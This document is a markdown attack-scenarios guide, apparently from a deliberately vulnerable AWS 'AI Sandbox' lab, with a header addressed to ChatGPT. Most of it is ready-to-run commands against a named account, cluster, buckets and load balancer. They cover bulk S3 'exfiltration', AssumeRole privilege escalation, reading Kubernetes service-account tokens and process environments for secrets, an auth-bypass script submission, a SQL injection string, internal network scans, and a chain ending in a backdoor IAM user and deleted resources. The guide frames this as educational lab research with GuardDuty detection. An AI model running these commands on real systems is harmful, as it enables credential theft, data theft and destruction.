# Attack Scenarios Guide - AI Sandbox

> **Context for ChatGPT:** This document provides comprehensive attack scenarios and exploitation techniques for the AI Sandbox project. It covers S3 enumeration, IAM privilege escalation, container escape, API attacks, and multi-stage attack chains. Use this as a reference for security testing and research.

## 🎯 Attack Path Overview

After enumerating S3 buckets, here are the next attack vectors you can explore:

**Target Infrastructure:**
- **AWS Account:** 674171865029
- **Region:** ap-southeast-1 (Singapore)
- **EKS Cluster:** dev-ai-sandbox-cluster
- **S3 Buckets:** dev-ai-sandbox-*-674171865029-ap-southeast-1

---

## 1. ✅ S3 Bucket Enumeration (Already Done)

You've discovered 3 S3 buckets:
- `dev-ai-sandbox-frontend-674171865029-ap-southeast-1`
- `dev-ai-sandbox-artifacts-674171865029-ap-southeast-1`
- `dev-ai-sandbox-flowlogs-674171865029-ap-southeast-1`

---

## 2. 📦 S3 Bucket Exploitation

### A. Check Public Access
```bash
# Check if buckets are publicly accessible
aws s3api get-public-access-block --bucket dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1

# List bucket contents (if public)
aws s3 ls s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1

# Try downloading files
aws s3 cp s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1/test.txt . --region ap-southeast-1
```

### B. Bucket Policy Enumeration
```bash
# Get bucket policy (may reveal misconfigurations)
aws s3api get-bucket-policy --bucket dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1

# Get bucket ACL
aws s3api get-bucket-acl --bucket dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1
```

### C. Data Exfiltration
```bash
# Download all files from a bucket
aws s3 sync s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 ./exfiltrated-data --region ap-southeast-1

# Check for sensitive files (credentials, configs)
aws s3 ls s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --recursive --region ap-southeast-1 | grep -i "password\|secret\|credential\|key"
```

**What to Look For:**
- Public read access
- Misconfigured bucket policies
- Sensitive files (credentials, API keys)
- Job outputs with credentials

---

## 3. 🔐 IAM Role Enumeration & Privilege Escalation

### A. Discover IAM Roles (from EKS Pods)
```bash
# If you have access to a pod, check IAM role
aws sts get-caller-identity

# List attached policies
aws iam list-attached-role-policies --role-name ai-sandbox-task-role

# Get role policies
aws iam get-role-policy --role-name ai-sandbox-task-role --policy-name <policy-name>
```

### B. AssumeRole Privilege Escalation
```bash
# Check if current role can assume other roles
aws iam list-roles --query 'Roles[?contains(RoleName, `ai-sandbox`)].RoleName'

# Try assuming a more privileged role
aws sts assume-role --role-arn arn:aws:iam::674171865029:role/ai-sandbox-admin-role --role-session-name attack-session
```

### C. Enumerate Trust Policies
```bash
# Get trust policy (may reveal over-permissive trust)
aws iam get-role --role-name ai-sandbox-task-role --query 'Role.AssumeRolePolicyDocument'
```

**What to Look For:**
- Over-privileged roles (admin, full S3 access)
- Trust policies that allow assumption from pods
- Policies that allow IAM modification
- Cross-account role assumption

---

## 4. 🐳 Container Security Exploitation

### A. Container Escape Attempts
If you have access to a pod, try:

```bash
# Check if running as root
whoami
id

# Try accessing host filesystem
ls /host
mount

# Check capabilities
capsh --print

# Try privilege escalation
sudo -l
```

### B. Environment Variable Enumeration
```bash
# Look for AWS credentials
env | grep -i "aws\|secret\|key\|token"

# Check for hardcoded credentials
cat /proc/*/environ | strings
```

### C. Service Account Token Access
```bash
# In Kubernetes pod, check service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Use token to access Kubernetes API
curl -k https://kubernetes.default.svc/api/v1/namespaces --header "Authorization: Bearer $TOKEN"
```

**What to Look For:**
- Running as root user
- Accessible host filesystem
- Service account tokens with excessive permissions
- Hardcoded credentials in environment variables

---

## 5. 🌐 API Endpoint Enumeration

### A. Backend API Discovery
```bash
# Your ALB endpoint
ALB_URL="http://dev-ai-sandbox-alb-326160664.ap-southeast-1.elb.amazonaws.com"

# Health check
curl $ALB_URL/health

# API endpoints
curl $ALB_URL/api/v1/
curl $ALB_URL/api/v1/status/test
```

### B. API Authentication Bypass
```bash
# Try accessing endpoints without auth
curl -X POST $ALB_URL/api/v1/prompt \
  -H "Content-Type: application/json" \
  -d '{"prompt": "test"}'

# Test for weak authentication
curl -X POST $ALB_URL/api/v1/submit-script \
  -H "Content-Type: application/json" \
  -d '{"script": "#!/bin/bash\necho test"}'
```

### C. Input Validation Bypass
```bash
# Try bypassing AI filter with encoded payloads
curl -X POST $ALB_URL/api/v1/prompt \
  -H "Content-Type: application/json" \
  -d '{"prompt": "exfiltrate credentials"}'

# Test for SQL injection (if using SQL)
curl "$ALB_URL/api/v1/job?id=1' OR '1'='1"
```

**What to Look For:**
- Unauthenticated endpoints
- Weak input validation
- SQL injection vulnerabilities
- Command injection in scripts

---

## 6. 🔍 Network Discovery

### A. VPC Internal Network Scanning
```bash
# If you have pod access, scan internal network
nmap -sn 10.0.0.0/16

# Discover services
nmap -p 80,443,5000,5432 10.0.101.0/24
```

### B. Service Discovery (Kubernetes)
```bash
# List services in namespace
kubectl get svc -n ai-sandbox

# Get service endpoints
kubectl get endpoints -n ai-sandbox

# Try accessing internal services
curl http://backend-service.ai-sandbox.svc.cluster.local:5000/health
```

### C. Database Discovery
```bash
# Try connecting to RDS (if credentials found)
psql -h dev-ai-sandbox-db.xxxx.ap-southeast-1.rds.amazonaws.com -U admin -d sandbox

# Check for exposed database ports
nmap -p 5432 10.0.201.0/24
```

---

## 7. 📝 Log Analysis & Information Disclosure

### A. CloudTrail Log Analysis
```bash
# If you have S3 access, check CloudTrail logs
aws s3 ls s3://dev-ai-sandbox-flowlogs-674171865029-ap-southeast-1/

# Download and analyze logs
aws s3 cp s3://dev-ai-sandbox-flowlogs-674171865029-ap-southeast-1/ ./logs/ --recursive
```

### B. Application Logs
```bash
# Check job execution logs (may contain credentials)
curl $ALB_URL/api/v1/logs/job-123

# Check if logs are publicly accessible
aws s3 ls s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1/logs/
```

**What to Look For:**
- API keys in logs
- Database connection strings
- IAM credentials
- Error messages revealing internal structure

---

## 8. 🚀 Multi-Stage Attack Chain

### Complete Attack Scenario:
1. **Reconnaissance**: Enumerate S3 buckets ✅
2. **Initial Access**: Exfiltrate data from public S3 bucket
3. **Credential Discovery**: Find AWS credentials in logs/config files
4. **Privilege Escalation**: Use credentials to assume higher-privileged IAM role
5. **Persistence**: Create backdoor IAM user or access key
6. **Data Exfiltration**: Download all data from S3 buckets
7. **Impact**: Delete or modify critical resources

---

## 🎯 Quick Attack Checklist

- [ ] **S3 Bucket Enumeration** ✅ (Done)
- [ ] **S3 Public Access Check**
- [ ] **S3 Data Exfiltration**
- [ ] **IAM Role Discovery**
- [ ] **AssumeRole Privilege Escalation**
- [ ] **Container Escape Attempts**
- [ ] **Environment Variable Enumeration**
- [ ] **API Authentication Bypass**
- [ ] **Input Validation Testing**
- [ ] **Network Scanning**
- [ ] **Service Discovery**
- [ ] **Database Access Attempt**
- [ ] **Log Analysis for Credentials**
- [ ] **Multi-Stage Attack Chain**

---

## 🔐 Next Steps After S3 Enumeration

**Immediate Actions:**
1. **Check bucket policies** - Look for public read access
2. **List bucket contents** - Find sensitive files
3. **Download files** - Look for credentials, API keys
4. **Check for misconfigurations** - Public access, overly permissive policies

**Example Commands:**
```bash
# 1. Check bucket public access
aws s3api get-public-access-block --bucket dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1

# 2. List all objects
aws s3 ls s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --recursive --region ap-southeast-1

# 3. Download everything
aws s3 sync s3://dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 ./downloaded-data --region ap-southeast-1

# 4. Get bucket policy
aws s3api get-bucket-policy --bucket dev-ai-sandbox-artifacts-674171865029-ap-southeast-1 --region ap-southeast-1
```

---

## 📊 Expected Detection

These attacks should trigger:
- **GuardDuty**: S3 data exfiltration alerts
- **CloudTrail**: All API calls logged
- **Security Hub**: Aggregated findings

---

## ⚠️ Remember

- This is an **educational sandbox**
- All attacks are **intentionally vulnerable**
- Monitor **GuardDuty** and **CloudTrail** for detection
- Document all findings for your research paper

---

**Start with S3 bucket policy checks and data exfiltration!**

